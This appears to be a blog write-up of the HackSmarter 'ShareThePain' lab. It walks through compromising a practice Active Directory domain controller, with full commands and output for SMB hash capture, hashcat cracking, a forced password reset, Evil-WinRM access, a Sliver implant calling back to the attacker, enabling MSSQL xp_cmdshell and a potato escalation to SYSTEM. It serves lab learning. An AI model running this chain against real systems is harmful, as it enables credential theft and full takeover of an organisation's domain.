---
layout: post
title: "ShareThePain Writeup"
date: 2026-11-16
categories: [HackSmarter]
tags: [writeup, AD]
---

Technical overview for the ShareThePain HackSmarter room. Room: [here](https://www.hacksmarter.org/courses/7ee340aa-68ab-47da-b529-1590a71df378/take/31---machine-overview)

## Enumeration

Scanning:
```bash
rustscan -a 10.1.60.128 -- -A > scan.txt
```

I have been using `rustscan` more, in scenarios where loudness doesn't matter the speed of `rustscan` is really nice.

What it does:
- `rustscan` - the tool
- `-a` - all ports
- `192.x.x.x` - the target
- `--` - pass the cmd into nmap
- `-A` - the full intensive scan with nmap
- `> scan.txt` - redirect the output into a file for future reference

Key Findings from Scanning:
- Port 53 (DNS): A standard DNS service.
- Port 88 (Kerberos): The Kerberos authentication protocol
- Port 135 (MSRPC), 139 (NetBIOS), 445 (SMB): These ports are all related to Microsoft Windows networking and the Server Message Block (SMB) protocol. The presence of these ports indicates a strong possibility of an Active Directory environment.
- Port 3389 (RDP): The Remote Desktop Protocol, which allows for remote control of the machine.
- Domain Name: The scan identifies the domain name as hack.smarter.
- Hostname: The hostname is identified as DC01.hack.smarter.

In order to interact with the environment, we need to update our hosts file:

```bash
sudo vim /etc/hosts

cat /etc/hosts
...
10.1.60.128 hack.smarter
10.1.60.128 DC01.hack.smarter
```
We can begin!

## SMB Enumeration

Based off our findings, starting with SMB is a good first point.

```bash
┌──(kali㉿DESKTOP-1RNID3L)-[~/Documents/HackSmarter/ShareThePain]
└─$ smbclient -L //hack.smarter
Password for [WORKGROUP\kali]:

        Sharename       Type      Comment
        ---------       ----      -------
        ADMIN$          Disk      Remote Admin
        C$              Disk      Default share
        IPC$            IPC       Remote IPC
        NETLOGON        Disk      Logon server share
        Share           Disk
        SYSVOL          Disk      Logon server share
```
Nice, we can see some available shares, open to anonymous access!

Next, we check out the Share one:

```bash
┌──(kali㉿DESKTOP-1RNID3L)-[~/Documents/HackSmarter/ShareThePain]
└─$ smbclient //hack.smarter/Share
Password for [WORKGROUP\kali]:
Try "help" to get a list of possible commands.
smb: \> dir
  .                                   D        0  Mon Sep 15 18:59:57 2025
  ..                                DHS        0  Fri Sep  5 23:46:21 2025

                31292671 blocks of size 4096. 27263947 blocks available
smb: \>
```

lets see if we can write to it!

```bash
┌──(kali㉿DESKTOP-1RNID3L)-[~/Documents/HackSmarter/ShareThePain]
└─$ touch test.txt

┌──(kali㉿DESKTOP-1RNID3L)-[~/Documents/HackSmarter/ShareThePain]
└─$ smbclient //hack.smarter/share
Password for [WORKGROUP\kali]:
Try "help" to get a list of possible commands.
smb: \> put test.txt
putting file test.txt as \test.txt (0.0 kB/s) (average 0.0 kB/s)
smb: \> dir
  .                                   D        0  Mon Nov 16 00:06:40 2026
  ..                                DHS        0  Fri Sep  5 23:46:21 2025
  test.txt                            A        0  Mon Nov 16 00:06:40 2026

                31292671 blocks of size 4096. 27263801 blocks available
smb: \>
```
As we can see, it is writeable -- meaning that we can try and steal an authenticated user's hash!

## Leveraging a Writeable Share

Tool: [`SMB_Killer.py`](https://github.com/overgrowncarrot1/SMB_Killer)

Command Syntax: 
```bash
python3 SMB_Killer.py -r [LISTENTER-IP] -l [TARGET-IP] -d hack.smarter -i tun0 -a Share -U '' -P '' -A
```
Explanation:
`-r` - The remote target's IP address.
`-l` - The attacker's listening IP address (your VPN IP).
`-d` - The Active Directory domain name.
`-i` - The attacker's network interface (e.g., tun0 for a VPN).
`-s` - The writable SMB share name (in this case, share).
`-A` - A flag to use all available attack methods (various file types).
Result: A hash for the user Bob.Ross is captured. The hash format is `NTLMv2`.

Useage:

```bash
┌──(kali㉿DESKTOP-1RNID3L)-[~/Documents/HackSmarter/ShareThePain/SMB_Killer]
└─$ python3 SMB_Killer.py -r 10.1.60.128 -l 10.200.97.254 -d hack.smarter -i tun0 -a Share -U '' -P '' -A
```

<img width="1246" height="720" alt="image" src="https://github.com/user-attachments/assets/0a90c1af-e734-4e1d-af52-b0db0ab1fc58" />

<img width="1462" height="805" alt="image" src="https://github.com/user-attachments/assets/bdbcbb9d-0937-4e76-acaa-566627c1334a" />

We got a ntlm hash for Bob.Ross!

## Hash Cracking with Hashcat

Take one of those hashes we got from SMBKiller, and crack it with hashcat:
```bash
┌──(kali㉿DESKTOP-1RNID3L)-[~/Documents/HackSmarter/ShareThePain]
└─$ hashcat bobross.hash /usr/share/wordlists/rockyou.txt bobross.hash
```

<img width="1455" height="272" alt="image" src="https://github.com/user-attachments/assets/0817032d-6715-4b38-93c1-61f300aa5303" />

Nice!

Lets verify it worked, NetExec is a powerful tool for this purpose:

Command:
```bash
netexec smb hack.smarter -u bob.ross -p <password> --shares
```

Explanation:
`netexec` - The NetExec utility (formerly known as CrackMapExec).
`smb` - Specifies the protocol to use.
`hack.smarter` - The target domain.
`-u bob.ross` - The username to authenticate with.
`-p <password>` - The clear-text password obtained from cracking the hash.
`--shares` - A module that attempts to list shares on the target, which is a good way to verify credentials.

<img width="1405" height="728" alt="image" src="https://github.com/user-attachments/assets/ec919ab9-1bf4-4367-8615-11f66a517e40" />

A successful login is confirmed, signifying that the Bob Ross user account is compromised.

## Loot Collection with Bloodhound

The goal is to find a path from the `Bob.Ross` user to the `Domain Admins` group.

[Loot collection:](https://www.netexec.wiki/ldap-protocol/bloodhound-ingestor)
```bash
nxc ldap <ip> -u user -p pass --bloodhound --collection All
```

I won't explain every command going further, but I will try to link resources that may be useful to learn more about them. In pen-testing a lot of the learning comes from doing, and even the best hackers and programmers have to look up syntax all the time!

<img width="1154" height="210" alt="image" src="https://github.com/user-attachments/assets/a82129b0-c089-49e7-8ef5-35b4c1e83541" />

Had a error with resolving the DC, lets try again:

<img width="1146" height="224" alt="image" src="https://github.com/user-attachments/assets/97fe40b1-26d8-480c-bb86-1e953ecbc1b2" />

Nice, time to injest into

## Bloodhound

<img width="1162" height="711" alt="image" src="https://github.com/user-attachments/assets/72ff7a34-5d65-4930-bbaa-ea38038739f9" />

<img width="428" height="164" alt="image" src="https://github.com/user-attachments/assets/5337f234-bdbb-4ffd-9d32-1a13f7e6f2fe" />

Nice, we have the graph to explore now.

Back to what I said before, "The goal is to find a path from the `Bob.Ross` user to the `Domain Admins` group."

Lets check out the graph, starting at bob.ross:

<img width="1530" height="534" alt="image" src="https://github.com/user-attachments/assets/df53592f-1e91-41dc-b793-b8284fb3123d" />

Cool, with outbound object control over Alice, we can get further into their domain!

## Alice Password Change

We will be following this:

<img width="372" height="186" alt="image" src="https://github.com/user-attachments/assets/22786914-37b6-4be0-a372-97dee5676018" />

For our purposes:

```bash
net rpc password "alice.wonderland" "newPassword123" -U "hack.smarter"/"Bob.Ross"%'<password>' -S "10.1.60.128"
```

<img width="1319" height="285" alt="image" src="https://github.com/user-attachments/assets/3d2805ee-e6c9-4e0d-bdbc-214bcc25fb28" />

Alice.Wonderland has been compromised!

## Evil-WinRM

<img width="1492" height="485" alt="image" src="https://github.com/user-attachments/assets/87eee6e7-387d-4220-ab03-22a19451cad8" />

We can see that as alice is a member of the remote management group. "Members of this group can access WMI resources over management protocols (such as WS-Management via the Windows Remote Management service). This applies only to WMI namespaces that grant access to the user."

Tool: [Evil-WinRM](https://github.com/hackplayers/evil-winrm)

Command:
```bash
evil-winrm -u alice.wonderland -p newPassword123 -i dc01.hack.smarter
```
Explanation:
`-u` - The username to authenticate as.
`-p` - The password for the user.
`-i` - The hostname or IP of the target machine.

```bash
                                                                                                                                                                   
┌──(kali㉿kali)-[~/Documents/HackSmarter/ShareThePain]
└─$ evil-winrm -u alice.wonderland -p 'newPassword123' -i dc01.hack.smarter
                                        
Evil-WinRM shell v3.9
                                        
Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline
                                        
Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion
                                        
Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\alice.wonderland\Documents>
```

Lets look for the user flag!

<img width="854" height="610" alt="image" src="https://github.com/user-attachments/assets/f5a38462-d23b-4730-ba02-809e783985f0" />

Nice, we also found a .ssh file, might be useful later!

## Priv Esc

nothing in the .ssh

<img width="711" height="263" alt="image" src="https://github.com/user-attachments/assets/56e0bbfb-f46b-43ad-9f4a-878d58279e53" />

Seems like we would want to try and take advantage of the Administrator user!

<img width="601" height="334" alt="image" src="https://github.com/user-attachments/assets/dd7f7ad0-b4b1-4d0a-8dc8-cc06ad2df218" />

SQL is found in the machine, but was not running from the outside. Lets verify this with `netstat`

```bash
*Evil-WinRM* PS C:\> netstat -ano | findstr LISTENING
```
Explanation:
- `netstat -ano` - Lists all active TCP connections, listening ports, and the corresponding Process ID (PID).
- ` | findstr LISTENING` - Pipes the output and filters for lines that contain the word "LISTENING."

Im looking for port 1433, which I know is for a MSSQL server:

<img width="682" height="531" alt="image" src="https://github.com/user-attachments/assets/50a20abf-7955-4c34-9bb5-87e2ef8d93dd" />

And we can see just that, however the listening address is 127.0.0.1, which means it is only accessible from the local host.

## Pivoting with Sliver C2

We need to connect to a port that is only available internally, using a C2 (command and control) framework such as Sliver helps us with that!

<img width="841" height="379" alt="image" src="https://github.com/user-attachments/assets/93cc17b9-9a70-4bb8-8242-b6732afc7d6e" />

```bash
[server] sliver > generate --mtls 10.200.97.254:443 --os windows --save ~/Documents/HackSmarter/ShareThePain/priv.exe

[*] Generating new windows/amd64 implant binary
[*] Symbol obfuscation is enabled
[*] Build completed in 3m40s
[*] Implant saved to /root/Documents/HackSmarter/ShareThePain/priv.exe

[server] sliver > 
```

To transfer, I'm going to use a Evil-WinRM to upload the executable.

Sliver:
```bash
[server] sliver > mtls -L 10.200.97.254 -l 443

[*] Starting mTLS listener ...

[*] Successfully started job #1

[server] sliver > 
```

On the Target (WinRM):

<img width="973" height="81" alt="image" src="https://github.com/user-attachments/assets/c6b5604c-5251-4d3e-98f7-25d46e6b8db0" />

Now we run:

```bash
*Evil-WinRM* PS C:\Users\alice.wonderland\Documents> ./priv.exe
*Evil-WinRM* PS C:\Users\alice.wonderland\Documents> 
```

<img width="1017" height="196" alt="image" src="https://github.com/user-attachments/assets/94e07b99-2e67-4086-bde3-ec3d8ca4b8ba" />

Configure Proxychains: To use your tools through the SOCKS proxy, you must configure Proxychains.
Command: sudo nano /etc/proxychains4.conf
Modification: Change the proxy settings at the bottom of the file to:
socks5 127.0.0.1 1081

With the SOCKS proxy running, you can now connect to the MSSQL database and attempt to gain command execution.

Connect to MSSQL: Use the mssqlclient.py tool from the Impacket suite to connect through your proxy.
Command: 

```bash
┌──(kali㉿kali)-[~/Documents/HackSmarter/ShareThePain]
└─$ proxychains -q impacket-mssqlclient 'hack.smarter'/'alice.wonderland:newPassword123'@127.0.0.1 -windows-auth
```

<img width="818" height="239" alt="image" src="https://github.com/user-attachments/assets/1468532d-ccb0-433a-a2ca-b58ce4d5706a" />

Nice!

## SQL Exploitation

From a past box, I remember we can use `xp_cmdshell` to get RCE. After we gain RCE, we can run cmds as whoever owns this service, most likely a higher authority than alice!

I found an [article](https://www.dbaservices.com.au/blog/enable-xp_cmdshell-using-sp_configure-run-batch-file-from-xp_cmdshell) saying how to do this, lets try it out

```
-- Step 1: Allow advanced options to be changed
EXEC sp_configure 'show advanced options', 1;
GO

-- Step 2: Apply the change
RECONFIGURE;
GO

-- Step 3: Enable xp_cmdshell
EXEC sp_configure 'xp_cmdshell', 1;
GO

-- Step 4: Apply the change
RECONFIGURE;
GO
```

Here:
```sql
SQL (HACK\alice.wonderland  dbo@master)> EXEC sp_configure 'show advanced options', 1;
INFO(DC01\SQLEXPRESS): Line 185: Configuration option 'show advanced options' changed from 1 to 1. Run the RECONFIGURE statement to install.
SQL (HACK\alice.wonderland  dbo@master)> GO
ERROR(DC01\SQLEXPRESS): Line 1: Could not find stored procedure 'GO'.
SQL (HACK\alice.wonderland  dbo@master)> RECONFIGURE
SQL (HACK\alice.wonderland  dbo@master)> EXEC sp_configure 'xp_cmdshell', 1;
INFO(DC01\SQLEXPRESS): Line 185: Configuration option 'xp_cmdshell' changed from 1 to 1. Run the RECONFIGURE statement to install.
SQL (HACK\alice.wonderland  dbo@master)> RECONFIGURE
```

<img width="599" height="344" alt="image" src="https://github.com/user-attachments/assets/ea678e20-41fa-4805-9327-5a492e3e7911" />

Nice!

## Priv Esc with Potato Attack

Instantly, `SeImpersonatePrivilege - Enabled` pops out as exploitable

<img width="587" height="182" alt="image" src="https://github.com/user-attachments/assets/0db38b51-a970-412a-9a67-d8daeb1a5fce" />

<img width="688" height="253" alt="image" src="https://github.com/user-attachments/assets/1010f792-44db-4464-ad54-f50d6547c861" />

We have the potato on our machine, lets try to execute it:

<img width="723" height="423" alt="image" src="https://github.com/user-attachments/assets/37fe8b88-6ff1-461a-bc7f-d62d3c572477" />

It works, now lets try with the SQL user!

For this, we are going back to sliver:

<img width="671" height="434" alt="image" src="https://github.com/user-attachments/assets/829b46dc-4136-4c37-90e1-232a48b931e2" />

Now that the exe is in a place our SQL user can access, we will run it:

<img width="515" height="44" alt="image" src="https://github.com/user-attachments/assets/0234d588-8247-4433-a227-1a0711080c9b" />

It hangs, and we see a new session pop!

<img width="908" height="136" alt="image" src="https://github.com/user-attachments/assets/375391c9-6e22-4547-bef0-06fcb68a9bd8" />

Lets interact with it:

```bash
[server] sliver (MANY_REPRESENTATIVE) > sessions

 ID         Transport   Remote Address      Hostname   Username                      Operating System   Health  
========== =========== =================== ========== ============================= ================== =========
 e32eebc9   mtls        10.1.60.128:50292   DC01       NT Service\MSSQL$SQLEXPRESS   windows/amd64      [ALIVE] 
 1adcd641   mtls        10.1.60.128:50070   DC01       HACK\alice.wonderland         windows/amd64      [ALIVE] 

[server] sliver (MANY_REPRESENTATIVE) > sessions -i e32eebc9

[*] Active session MANY_REPRESENTATIVE (e32eebc9)

[server] sliver (MANY_REPRESENTATIVE) > whoami

Logon ID: NT Service\MSSQL$SQLEXPRESS
[*] Current Token ID: NT Service\MSSQL$SQLEXPRESS
[server] sliver (MANY_REPRESENTATIVE) > shell

1u
[*] Shell management: `shell ls`, `shell attach <id>`
[*] Escape: press Ctrl-] to return to the Sliver client
[*] Opening shell tunnel ...

[*] Started remote shell [1] with pid 5952

PS C:\Windows\system32> 
```
*(ignoring the opsec warning)*

<img width="752" height="728" alt="image" src="https://github.com/user-attachments/assets/7cc684ed-b089-436a-8e8c-d124d7aa7dc3" />

Nice, new lets try and finalize our priv esc.

```bash
PS C:\Temp> ./god.exe -cmd "cmd /c C:\Temp\priv.exe"
```

This gave us:

<img width="922" height="244" alt="image" src="https://github.com/user-attachments/assets/358a7373-c8e3-4bfc-8a24-b525dc7713c3" />

```bash
[server] sliver (MANY_REPRESENTATIVE) > shell

1u
[*] Shell management: `shell ls`, `shell attach <id>`
[*] Escape: press Ctrl-] to return to the Sliver client
[*] Opening shell tunnel ...

[*] Started remote shell [1] with pid 3836

PS C:\Temp> whoami
whoami
nt authority\system
```

Nice, we got root!

Lets find the flag, I am assuming it is also on their desktop:

```Powershell
PS C:\Temp> cd C:\Users\Administrator\Desktop\
cd C:\Users\Administrator\Desktop\
PS C:\Users\Administrator\Desktop> dir
dir


    Directory: C:\Users\Administrator\Desktop


Mode                 LastWriteTime         Length Name                                                                 
----                 -------------         ------ ----                                                                 
-a----          9/2/2025   6:46 PM           2308 Microsoft Edge.lnk                                                   
-a----          9/3/2025   2:10 PM            126 root.txt                                                             


PS C:\Users\Administrator\Desktop> 
```

And we got the final flag!

<img width="508" height="83" alt="image" src="https://github.com/user-attachments/assets/08779c7a-6560-4321-ba01-a05d0a751fd2" />

Nice, im glad we dont have to worry about cleanup lol

## Notes

This was a part of the "Hack With Me: Active Directory" module from HackSmarter, I'd highly recommend their content, both free and paid!

Thank you for reading!
